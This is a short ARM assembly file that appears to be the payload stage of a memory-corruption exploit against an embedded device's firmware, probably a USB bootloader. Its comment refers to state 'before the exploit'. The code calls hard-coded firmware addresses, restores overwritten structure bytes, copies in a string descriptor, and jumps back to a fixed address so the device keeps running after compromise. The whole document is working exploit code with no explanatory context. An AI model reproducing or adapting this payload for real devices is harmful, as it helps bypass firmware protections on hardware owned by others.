.arm
@ data: [0x00..0x14) g+0x24..g+0x38 as they were before the exploit, [0x14..) string descriptor 2 (its first byte is its length)
  ldr lr, =0x20000418
  blx lr
  ldr r4, =0x2203fff8
  ldr r4, [r4]
  ldr r5, =0x22028220
  add r0, r4, #0x24
  mov r1, r5
  mov r2, #0x14
1:
  ldr r3, [r1], #4
  str r3, [r0], #4
  subs r2, r2, #4
  bne 1b
  add r1, r5, #0x14
  add r0, r4, #0x170
  add r0, r0, #0xb
  ldrb r2, [r1]
2:
  ldrb r3, [r1], #1
  strb r3, [r0], #1
  subs r2, r2, #1
  bne 2b
  ldr r0, =0x22028220
  mov r1, #0x40
  ldr r2, =0x2000aa40
  blx r2
  ldr lr, =0x200048d4
  bx lr
.ltorg
